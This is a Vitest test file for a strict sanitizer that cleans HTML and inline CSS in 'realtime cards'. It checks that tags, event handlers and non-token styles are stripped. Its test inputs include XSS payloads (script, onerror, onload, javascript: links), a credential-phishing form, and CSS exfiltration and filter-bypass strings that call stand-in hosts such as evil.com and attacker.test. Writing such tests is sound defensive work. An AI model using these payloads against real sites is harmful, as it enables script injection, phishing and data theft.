// @vitest-environment jsdom
import { describe, it, expect } from 'vitest';
import {
    SanitizeRealtimeCardHtml,
    SanitizeRealtimeCardStyleValue,
} from '../lib/rich-text/realtime-card-sanitize';

describe('SanitizeRealtimeCardHtml (Level 2 strict sanitizer)', () => {
    describe('blocks XSS, exfiltration, and forbidden tags', () => {
        it('strips <script>, <style>, <iframe>, <object>, <embed>, and their dangerous payloads', () => {
            const dirty = [
                '<div>Safe text</div>',
                '<script>alert("xss")</script>',
                '<style>body { background: url(https://evil.com/leak); }</style>',
                '<iframe src="https://evil.com"></iframe>',
                '<object data="https://evil.com/x.swf"></object>',
                '<embed src="https://evil.com/x.swf">',
            ].join('');
            const out = SanitizeRealtimeCardHtml(dirty);
            expect(out).toContain('<div>Safe text</div>');
            expect(out.toLowerCase()).not.toContain('<script');
            expect(out.toLowerCase()).not.toContain('alert(');
            expect(out.toLowerCase()).not.toContain('<style');
            expect(out.toLowerCase()).not.toContain('evil.com');
            expect(out.toLowerCase()).not.toContain('<iframe');
            expect(out.toLowerCase()).not.toContain('<object');
            expect(out.toLowerCase()).not.toContain('<embed');
        });

        it('strips <img>, <video>, <audio>, <link>, <meta>, <base>, <foreignObject>, <use>, <image>, <animate>, <set>, and SVG event handlers', () => {
            const dirty = [
                '<img src="https://attacker.test/pixel.png" onerror="alert(1)">',
                '<svg onload="alert(2)"><foreignObject><script>alert(3)</script></foreignObject><use href="https://attacker.test/x.svg#a"></use><image xlink:href="https://attacker.test/x.png"></image><animate attributeName="x" to="10"></animate><set attributeName="fill" to="red"></set></svg>',
                '<video src="https://attacker.test/v.mp4"></video>',
                '<audio src="https://attacker.test/a.mp3"></audio>',
                '<link rel="stylesheet" href="https://attacker.test/font.css">',
                '<meta http-equiv="refresh" content="0;url=https://attacker.test">',
                '<base href="https://attacker.test/">',
                '<p>Kept</p>',
            ].join('');
            const out = SanitizeRealtimeCardHtml(dirty);
            expect(out).toContain('<p>Kept</p>');
            for (const banned of [
                '<img',
                '<video',
                '<audio',
                '<link',
                '<meta',
                '<base',
                'foreignobject',
                '<script',
                '<use',
                '<image',
                '<animate',
                '<set',
                'attacker.test',
                'onerror',
                'onload',
                'href',
            ]) {
                expect(out.toLowerCase()).not.toContain(banned);
            }
        });

        it('strips <form>, <input>, <textarea>, <select> to prevent spoofed credential phishing', () => {
            const dirty =
                '<form action="https://phish.test/steal"><input type="password" name="pw"><textarea>x</textarea><select><option>a</option></select></form><p>Card body</p>';
            const out = SanitizeRealtimeCardHtml(dirty);
            expect(out).toContain('<p>Card body</p>');
            for (const banned of ['<form', '<input', '<textarea', '<select', 'phish.test']) {
                expect(out.toLowerCase()).not.toContain(banned);
            }
        });

        it('strips all on* event handlers, href/src/action attributes, and arbitrary data-* attributes', () => {
            const dirty =
                '<div onclick="alert(1)" onmouseover="alert(2)" data-evil="leak" data-mj-action-id="act-1" data-mj-variant="primary">' +
                '<a href="javascript:alert(3)">LinkText</a>' +
                '<button type="button" formaction="https://evil.test" data-mj-action-id="act-2">Click</button>' +
                '</div>';
            const out = SanitizeRealtimeCardHtml(dirty);
            expect(out.toLowerCase()).not.toContain('onclick');
            expect(out.toLowerCase()).not.toContain('onmouseover');
            expect(out.toLowerCase()).not.toContain('javascript:');
            expect(out.toLowerCase()).not.toContain('href=');
            expect(out.toLowerCase()).not.toContain('formaction');
            expect(out.toLowerCase()).not.toContain('data-evil');
            expect(out).toContain('data-mj-action-id="act-1"');
            expect(out).toContain('data-mj-variant="primary"');
            expect(out).toContain('data-mj-action-id="act-2"');
        });
    });

    describe('enforces strict --mj-* CSS-token-only inline style guard', () => {
        it('rejects CSS exfiltration, url(), @import, expression(), position fixed/sticky, and z-index', () => {
            expect(SanitizeRealtimeCardStyleValue('background-image: url(https://evil.test/x.png)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('background: url("data:image/svg+xml,...")')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('background: u/*comment*/rl(https://evil.test/x)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('background: u\\72l(https://evil.test/x)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('width: expression(alert(1))')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('@import url(https://evil.test/a.css)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('-moz-binding: url(https://evil.test/xbl)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('position: fixed; top: 0; left: 0; z-index: 99999')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('position: sticky; top: 0')).toBe('');
        });

        it('strips raw #hex, rgb(), rgba(), hsl(), named colors, and non-MJ CSS vars on color properties', () => {
            expect(SanitizeRealtimeCardStyleValue('color: #ff0000')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('background-color: rgb(255, 0, 0)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('background: rgba(0, 0, 0, 0.5)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('color: hsl(200, 50%, 50%)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('color: red')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('border: 1px solid #333')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('color: var(--custom-user-var)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('color: var(--mj-text-primary, #333)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('background: color-mix(in srgb, #ff0000 20%, transparent)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('background: color-mix(in srgb, red 20%, var(--mj-bg-surface))')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('background: linear-gradient(90deg, #ff0000, var(--mj-brand-primary))')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('background-image: linear-gradient(90deg, rgb(255,0,0), transparent)')).toBe('');
            expect(SanitizeRealtimeCardStyleValue('box-shadow: 0 2px 6px rgba(0, 0, 0, 0.2)')).toBe('');
        });

        it('permits var(--mj-*) tokens with safe fallbacks, color-mix(), gradients, repeat/minmax grids, and tokenized box-shadow', () => {
            const clean = SanitizeRealtimeCardStyleValue(
                'display: grid; grid-template-columns: repeat(3, 1fr); grid-template-rows: repeat(auto-fit, minmax(48px, 1fr)); gap: 8px; ' +
                    'color: var(--mj-text-primary, var(--mj-text-secondary)); ' +
                    'background: color-mix(in srgb, var(--mj-brand-primary) 16%, var(--mj-bg-surface)); ' +
                    'background-image: linear-gradient(135deg, var(--mj-brand-primary) 0%, color-mix(in srgb, var(--mj-brand-primary) 20%, transparent) 100%); ' +
                    'border: 1px solid var(--mj-border-default, transparent); border-radius: var(--mj-radius-md, 8px); ' +
                    'box-shadow: 0 2px 8px color-mix(in srgb, var(--mj-brand-primary) 18%, transparent); font-weight: 600;',
            );
            expect(clean).toContain('grid-template-columns: repeat(3, 1fr)');
            expect(clean).toContain('grid-template-rows: repeat(auto-fit, minmax(48px, 1fr))');
            expect(clean).toContain('color: var(--mj-text-primary, var(--mj-text-secondary))');
            expect(clean).toContain('background: color-mix(in srgb, var(--mj-brand-primary) 16%, var(--mj-bg-surface))');
            expect(clean).toContain(
                'background-image: linear-gradient(135deg, var(--mj-brand-primary) 0%, color-mix(in srgb, var(--mj-brand-primary) 20%, transparent) 100%)',
            );
            expect(clean).toContain('border: 1px solid var(--mj-border-default, transparent)');
            expect(clean).toContain('border-radius: var(--mj-radius-md, 8px)');
            expect(clean).toContain(
                'box-shadow: 0 2px 8px color-mix(in srgb, var(--mj-brand-primary) 18%, transparent)',
            );
        });

        it('permits radial-gradient with tokenized stops on background and background-image', () => {
            const radial = SanitizeRealtimeCardStyleValue(
                'background: radial-gradient(circle at top left, var(--mj-brand-primary) 0%, transparent 70%);',
            );
            expect(radial).toBe(
                'background: radial-gradient(circle at top left, var(--mj-brand-primary) 0%, transparent 70%)',
            );
        });

        it('strips unsafe declarations while keeping safe ones inside HTML style attributes', () => {
            const html =
                '<div class="mj-card-metric" style="color: #ff0000; background: var(--mj-bg-surface-sunken); padding: 8px; position: fixed; background-image: url(https://evil.test/a)">' +
                '<strong style="color: var(--mj-brand-primary)">42%</strong>' +
                '</div>';
            const out = SanitizeRealtimeCardHtml(html);
            expect(out).toContain('class="mj-card-metric"');
            expect(out).toContain('background: var(--mj-bg-surface-sunken)');
            expect(out).toContain('padding: 8px');
            expect(out).toContain('color: var(--mj-brand-primary)');
            expect(out).not.toContain('#ff0000');
            expect(out).not.toContain('position');
            expect(out).not.toContain('url(');
            expect(out).not.toContain('evil.test');
        });

        it('removes style attribute completely when all declarations are rejected', () => {
            const out = SanitizeRealtimeCardHtml('<div style="color: #123456; position: fixed">Hello</div>');
            expect(out).toBe('<div>Hello</div>');
        });
    });

    describe('permits safe inline <svg> visuals while blocking unsafe SVG attributes and raw colors', () => {
        it('keeps safe geometric SVG elements with tokenized var(--mj-*) / currentColor / none colors', () => {
            const svg =
                '<svg viewBox="0 0 120 36" width="120" height="36" role="img" aria-label="Trend" preserveAspectRatio="xMidYMid meet">' +
                '<polyline points="0,30 30,22 60,26 90,10 120,6" fill="none" stroke="var(--mj-brand-primary)" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"></polyline>' +
                '<circle cx="120" cy="6" r="3" fill="var(--mj-status-success)"></circle>' +
                '<g transform="translate(4, 2)"><text x="0" y="10" fill="currentColor" font-size="10" font-weight="600" text-anchor="start">Up</text></g>' +
                '</svg>';
            const out = SanitizeRealtimeCardHtml(svg);
            expect(out).toContain('<svg');
            expect(out).toContain('viewBox="0 0 120 36"');
            expect(out).toContain('<polyline');
            expect(out).toContain('stroke="var(--mj-brand-primary)"');
            expect(out).toContain('<circle');
            expect(out).toContain('fill="var(--mj-status-success)"');
            expect(out).toContain('transform="translate(4, 2)"');
            expect(out).toContain('fill="currentColor"');
        });

        it('strips raw hex/rgb/url() fills and strokes on SVG elements', () => {
            const svg =
                '<svg viewBox="0 0 24 24">' +
                '<rect x="0" y="0" width="24" height="24" fill="#ff0000" stroke="rgb(255,0,0)"></rect>' +
                '<path d="M0 0 L10 10" fill="url(https://evil.test/x#g)" stroke="url(#grad)"></path>' +
                '</svg>';
            const out = SanitizeRealtimeCardHtml(svg);
            expect(out).toContain('<rect');
            expect(out).not.toContain('#ff0000');
            expect(out).not.toContain('rgb(');
            expect(out).not.toContain('url(');
            expect(out).not.toContain('evil.test');
        });
    });

    describe('edge cases', () => {
        it('returns empty string for null, undefined, and whitespace', () => {
            expect(SanitizeRealtimeCardHtml(null)).toBe('');
            expect(SanitizeRealtimeCardHtml(undefined)).toBe('');
            expect(SanitizeRealtimeCardHtml('   ')).toBe('');
        });
    });
});
